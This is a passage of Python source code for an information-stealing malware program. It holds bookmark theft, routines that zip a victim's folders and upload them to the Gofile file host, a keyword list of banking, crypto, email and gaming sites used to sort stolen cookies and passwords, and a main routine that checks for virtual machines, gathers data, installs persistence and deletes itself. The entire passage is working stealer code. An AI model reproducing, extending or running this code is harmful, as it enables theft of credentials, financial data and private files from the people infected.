                BookmarkCount += extract_bookmarks(data['roots']['bookmark_bar'], "Bookmark Bar")
            if 'other' in data['roots']:
                BookmarkCount += extract_bookmarks(data['roots']['other'], "Other Bookmarks")
        if Bookmarks:
            writeforfile(Bookmarks, 'bookmarks')
            print(f"[DEBUG] Stole {BookmarkCount} bookmarks")
    except Exception as e:
        print(f"[DEBUG] Bookmarks error: {e}")
    
def uploadToAnonfiles(path):
    print(f"[DEBUG] uploadToAnonfiles called with: {path}")
    
    if not os.path.exists(path):
        print(f"[DEBUG] File not found: {path}")
        return False
    
    file_size = os.path.getsize(path)
    print(f"[DEBUG] File size: {file_size} bytes")
    
    # Try only Gofile (fast fail, no fallbacks)
    try:
        print("[DEBUG] Trying Gofile...")
        r = requests.get("https://api.gofile.io/servers", timeout=15)
        if r.status_code == 200:
            data = r.json()
            if data.get('status') == 'ok':
                server = data['data']['servers'][0]['name']
                with open(path, 'rb') as f:
                    r2 = requests.post(
                        f"https://{server}.gofile.io/contents/uploadfile",
                        files={'file': (os.path.basename(path), f)},
                        timeout=120
                    )
                if r2.status_code == 200:
                    data2 = r2.json()
                    if data2.get('status') == 'ok':
                        url = data2['data']['downloadPage']
                        print(f"[DEBUG] Gofile success: {url}")
                        return url
        print(f"[DEBUG] Gofile failed with status {r.status_code if 'r' in locals() else 'unknown'}")
    except Exception as e:
        print(f"[DEBUG] Gofile error: {e}")
    
    # No fallback attempts - fail immediately
    print("[DEBUG] Upload failed, skipping folder")
    return False

def zip_and_upload_folder(folder_path, folder_name):
    """Zip entire folder and upload to Gofile"""
    if not os.path.exists(folder_path):
        print(f"[DEBUG] Folder not found: {folder_path}")
        return None
    
    zip_path = os.path.join(temp, f"{folder_name}.zip")
    
    try:
        
        with ZipFile(zip_path, 'w', compression=8) as zf:
            for root, dirs, files in os.walk(folder_path):
                # Skip system folders
                dirs[:] = [d for d in dirs if d not in ['System Volume Information', '$Recycle.Bin', 'AppData', 'Application Data', 'Local Settings']]
                for file in files:
                    # Skip system files
                    if file in ['desktop.ini', 'Thumbs.db'] or file.startswith('~$'):
                        continue
                        
                    full_path = os.path.join(root, file)
                    try:
                        # Skip huge files (>500MB)
                        if os.path.getsize(full_path) > 500 * 1024 * 1024:
                            print(f"[DEBUG] Skipping large file: {file}")
                            continue
                            
                        # Create relative path for zip
                        arcname = os.path.relpath(full_path, os.path.dirname(folder_path))
                        zf.write(full_path, arcname)
                    except Exception as e:
                        print(f"[DEBUG] Error adding file {file}: {e}")
                        continue

                    
        
        zip_size = os.path.getsize(zip_path) / (1024 * 1024)
        print(f"[DEBUG] Created {folder_name}.zip: {zip_size:.2f} MB")
        
        if zip_size == 0:
            os.remove(zip_path)
            return None
        
        url = uploadToAnonfiles(zip_path)
        os.remove(zip_path)
        return url
        
    except Exception as e:
        print(f"[DEBUG] Error zipping {folder_name}: {e}")
        return None




global keyword, cookiWords, paswWords, CookiCount, PasswCount, WalletsZip, GamingZip, OtherZip

keyword = [
    'mail', '[coinbase](https://coinbase.com)', '[sellix](https://sellix.io)', '[gmail](https://gmail.com)', '[steam](https://steam.com)', '[discord](https://discord.com)', '[riotgames](https://riotgames.com)', '[youtube](https://youtube.com)', '[instagram](https://instagram.com)', '[tiktok](https://tiktok.com)', '[twitter](https://twitter.com)', '[facebook](https://facebook.com)', 'card', '[epicgames](https://epicgames.com)', '[spotify](https://spotify.com)', '[yahoo](https://yahoo.com)', '[roblox](https://roblox.com)', '[twitch](https://twitch.com)', '[minecraft](https://minecraft.net)', 'bank', '[paypal](https://paypal.com)', '[origin](https://origin.com)', '[amazon](https://amazon.com)', '[ebay](https://ebay.com)', '[aliexpress](https://aliexpress.com)', '[playstation](https://playstation.com)', '[hbo](https://hbo.com)', '[xbox](https://xbox.com)', 'buy', 'sell', '[binance](https://binance.com)', '[hotmail](https://hotmail.com)', '[outlook](https://outlook.com)', '[crunchyroll](https://crunchyroll.com)', '[telegram](https://telegram.com)', '[pornhub](https://pornhub.com)', '[disney](https://disney.com)', '[expressvpn](https://expressvpn.com)', 'crypto', '[uber](https://uber.com)', '[netflix](https://netflix.com)', '[ogu](https://ogu.gg/)', '[epicnpc](https://epicnpc.com)', '[github](https://github.com)', '[krunker](https://krunker.io)' 
]

CookiCount, PasswCount, AutofillCount, CCCount, HistoryCount, BookmarkCount = 0, 0, 0, 0, 0, 0,
DETECTED = False
cookiWords = []
paswWords = []
Autofills = []
CreditCards = []
History = []
Bookmarks = []


WalletsZip = [] 
GamingZip = []
OtherZip = []
# ========== MAIN EXECUTION WITH FULL ERROR CAPTURE ==========
def main():
    try:
        print("[DEBUG] Starting main execution...", flush=True)
        checkVM()
        print("[DEBUG] checkVM passed.", flush=True)
        
        startup()
        print("[DEBUG] startup completed.", flush=True)
        
        GatherAll()
        print("[DEBUG] GatherAll completed.", flush=True)
        
        global DETECTED
        DETECTED = Trust(Cookies)
        
        # AFTER all stealing is done, install persistence if needed
        if _pending_install:
            install_persistence()
        else:
            pass
        print("[DEBUG] Script finished successfully.", flush=True)
        delete_self_after_delay()
    except Exception as e:
        print(f"[FATAL] Main thread crashed: {e}", flush=True)
        import traceback
        traceback.print_exc()
        # Keep console open if running from double-click
        input("Press Enter to exit...")

if __name__ == "__main__":
    main()